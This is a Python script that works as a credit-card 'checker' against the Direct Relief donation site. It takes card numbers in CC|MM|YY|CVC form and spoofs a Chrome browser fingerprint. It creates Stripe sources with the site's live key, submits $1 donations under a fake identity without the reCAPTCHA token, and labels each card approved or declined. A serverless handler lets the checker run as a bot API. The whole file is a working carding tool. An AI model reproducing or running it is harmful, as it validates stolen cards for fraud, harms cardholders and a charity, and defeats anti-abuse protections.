import json
import random
import re
import uuid
import time

from curl_cffi import requests

CREDITS = '@dotJSX'
PAGE = 'https://donate.directrelief.org/give/647931'
CAMPAIGN = '647931'
STRIPE_KEY = 'pk_live_h5ocNWNpicLCfBJvLialXsb900SaJnJscz'
RECAPTCHA_KEY = '6LcwtHkpAAAAABHUXtvKCZQ645083zUdeimy8NlP'
GATEWAY_ID = '36031'
DESIGNATION_ID = 179267
APPLICATION_ID = '23603'
AMOUNT = 1

version = random.randint(130, 152)
UA = (f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      f'(KHTML, like Gecko) Chrome/{version}.0.0.0 Safari/537.36')
CH_UA = (f'"Chromium";v="{version}", "Not?A_Brand";v="24", '
         f'"Google Chrome";v="{version}"')

HEADERS = {
    'accept-language': 'en-US,en;q=0.9',
    'sec-ch-ua': CH_UA,
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'user-agent': UA,
}


def parse_card(text):
    parts = [p.strip() for p in text.split('|')]
    if len(parts) != 4:
        raise ValueError('format must be CC|MM|YY|CVC')

    number, month, year, cvc = (re.sub(r'\D', '', p) for p in parts)

    if not 12 <= len(number) <= 19:
        raise ValueError('card number must be 12-19 digits')
    if not month or not 1 <= int(month) <= 12:
        raise ValueError('expiry month must be 01-12')
    if not year:
        raise ValueError('expiry year required')
    if not 3 <= len(cvc) <= 4:
        raise ValueError('CVC must be 3-4 digits')

    return {
        'number': number,
        'exp_month': f'{int(month):02d}',
        'exp_year': f'{int(year) % 100:02d}',
        'cvc': cvc,
    }


def make_session():
    """Create session without browser/playwright - works on Vercel"""
    session = requests.Session(impersonate='chrome')
    
    session.get(PAGE, headers={
        **HEADERS,
        'accept': 'text/html,application/xhtml+xml,*/*;q=0.8',
        'sec-fetch-dest': 'document',
        'sec-fetch-mode': 'navigate',
        'sec-fetch-site': 'none',
        'upgrade-insecure-requests': '1',
    })
    
    if not session.cookies.get('CSRF-TOKEN'):
        session.get(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}',
            headers={**HEADERS, 'referer': PAGE})
    
    csrf = session.cookies.get('CSRF-TOKEN', '')
    if not csrf:
        raise RuntimeError('csrf token missing')
    return session, csrf


def stripe_id():
    return str(uuid.uuid4()) + uuid.uuid4().hex[:6]


def make_source(session, card):
    resp = session.post(
        'https://api.stripe.com/v1/sources',
        headers={
            **HEADERS,
            'accept': 'application/json',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://js.stripe.com',
            'priority': 'u=1, i',
            'referer': 'https://js.stripe.com/',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
        },
        data={
            'referrer': 'https://donate.directrelief.org',
            'type': 'card',
            'card[number]': card['number'],
            'card[cvc]': card['cvc'],
            'card[exp_month]': card['exp_month'],
            'card[exp_year]': card['exp_year'],
            'guid': stripe_id(),
            'muid': stripe_id(),
            'sid': stripe_id(),
            'payment_user_agent': 'stripe.js/8444022167; stripe-js-v3/8444022167; card-element',
            'client_attribution_metadata[client_session_id]': str(uuid.uuid4()),
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'card',
            'client_attribution_metadata[merchant_integration_version]': '2017',
            'key': STRIPE_KEY,
        })

    data = resp.json()
    if resp.status_code != 200 or not data.get('id'):
        raise RuntimeError(data.get('error', {}).get('message', 'stripe source failed'))
    if data.get('status') not in (None, 'chargeable'):
        raise RuntimeError(f"card rejected ({data.get('status')})")
    return data


def build_payload(source, token, email):
    return {
        'payment': {
            'raw_currency_code': 'USD',
            'paypal': {'status': 'ready'},
            'paypal_commerce': {'status': 'ready'},
            'venmo': {'status': 'ready'},
            'ach': {'status': 'ready'},
            'stripe': {'status': 'ready', 'source': source},
            'cc': {'status': 'inactive'},
            'creditee_team_id': None,
            'method': 'Stripe',
            'gateway': {
                'id': GATEWAY_ID,
                'name': 'STRIPE',
                'status': 'ACTIVE',
                'currency': 'USD',
            },
        },
        'frequency': 'one-time',
        'items': [{
            'type': 'donation',
            'product_name': 'Donation',
            'raw_final_price': AMOUNT,
            'previous_frequency_price': '',
        }],
        'fundraising_page_id': None,
        'fundraising_team_id': None,
        'designation_id': DESIGNATION_ID,
        'answers': [],
        'billing_address1': '21420 N 14th Ave',
        'billing_address2': '',
        'billing_city': 'Phoenix',
        'billing_state': 'AZ',
        'billing_postal_code': '85027',
        'billing_country': 'US',
        'comment': None,
        'member_name': 'adam pro',
        'member_email_address': email,
        'member_phone': '9876567876',
        'is_anonymous': False,
        'opt_in': False,
        'opt_in_wording': ('I would like to receive periodic emails from Direct Relief '
                           'with program news and insights.'),
        'application_id': APPLICATION_ID,
        'billing_first_name': 'adam',
        'billing_last_name': 'pro',
        'fee_on_top': True,
        'fixed_fot_percent': 0,
        'fixed_fot_enabled': False,
        'fee_on_top_amount': 0.34,
        'gross_adjustment': {
            'applied_application_fee_percent': '0.75',
            'applied_processor_fee_percent': '2.40',
            'applied_raw_processor_fee_flat': '0.30',
            'applied_flex_rate_percent': '0.00',
            'raw_processor_fee_amount': '0.33',
            'raw_application_fee_amount': '0.01',
            'raw_flex_rate_amount': '0.00',
        },
        'dedication': None,
        'company_name': None,
        'member_first_name': 'adam',
        'member_last_name': 'pro',
        'token': token,
        'idempotency_key': str(uuid.uuid4()),
        'dafTransactionDetails': {},
    }


def read_message(status, body):
    try:
        data = json.loads(body)
    except (ValueError, TypeError):
        return (body or '').strip('"') or f'HTTP {status}'
    if isinstance(data, str):
        return data
    if isinstance(data, dict):
        for key in ('message', 'error', 'detail', 'reason'):
            value = data.get(key)
            if isinstance(value, str) and value.strip():
                return value.strip()
    return f'HTTP {status}'


def check_card(card_number, exp_month, exp_year, cvc, email='carterloius@hotmail.com'):
    """Main function - call this from your bot/API"""
    try:
        card = parse_card(f"{card_number}|{exp_month}|{exp_year}|{cvc}")
    except ValueError as exc:
        return {'status': 'error', 'message': str(exc)}
    
    try:
        session, csrf = make_session()
        source = make_source(session, card)
        
        # Get transaction estimates
        session.get(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}/transaction-estimates',
            params={'amex': 'false', 'amount': str(AMOUNT), 'currency': 'USD',
                    'fot': 'true', 'international': 'true',
                    'payment_method': 'Stripe', 'processor_name': 'STRIPE'},
            headers={**HEADERS, 'accept': 'application/json, text/plain, */*',
                     'referer': PAGE, 'sec-fetch-dest': 'empty',
                     'sec-fetch-mode': 'cors', 'sec-fetch-site': 'same-origin',
                     'x-xsrf-token': csrf})
        
        # Submit checkout (without recaptcha token - may still work)
        resp = session.post(
            f'https://donate.directrelief.org/frs-api/campaign/{CAMPAIGN}/checkout',
            headers={
                **HEADERS,
                'accept': 'application/json, text/plain, */*',
                'content-type': 'application/json;charset=UTF-8',
                'origin': 'https://donate.directrelief.org',
                'referer': PAGE,
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'x-xsrf-token': csrf,
            },
            json=build_payload(source, '', email))
        
        message = read_message(resp.status_code, resp.text)
        
        if resp.status_code in (200, 201):
            return {'status': 'approved', 'message': message, 'code': resp.status_code}
        elif resp.status_code == 402:
            return {'status': 'declined', 'message': message, 'code': resp.status_code}
        elif resp.status_code == 400:
            return {'status': 'rejected', 'message': message, 'code': resp.status_code}
        else:
            return {'status': 'error', 'message': message, 'code': resp.status_code}
            
    except Exception as exc:
        return {'status': 'error', 'message': str(exc)}


# For Vercel serverless function
def handler(request):
    """Vercel serverless handler"""
    try:
        if request.method == 'POST':
            data = json.loads(request.body)
            card = data.get('card', '')
            email = data.get('email', 'carterloius@hotmail.com')
            
            parts = card.split('|')
            if len(parts) < 4:
                return {
                    'statusCode': 400,
                    'body': json.dumps({'status': 'error', 'message': 'Invalid card format'})
                }
            
            result = check_card(parts[0], parts[1], parts[2], parts[3], email)
            return {
                'statusCode': 200,
                'body': json.dumps(result)
            }
        else:
            # GET - simple info
            return {
                'statusCode': 200,
                'body': json.dumps({'status': 'ok', 'message': 'Send POST with card parameter'})
            }
    except Exception as e:
        return {
            'statusCode': 500,
            'body': json.dumps({'status': 'error', 'message': str(e)})
        }


if __name__ == '__main__':
    # For local testing
    import sys
    if len(sys.argv) > 1:
        card_str = sys.argv[1]
        parts = card_str.split('|')
        if len(parts) >= 4:
            result = check_card(parts[0], parts[1], parts[2], parts[3])
            print(json.dumps(result, indent=2))
        else:
            print('Usage: python script.py CC|MM|YY|CVC')
    else:
        print('Vercel-compatible version. Deploy as API endpoint.')
        print('POST {"card": "CC|MM|YY|CVC"} to test.')
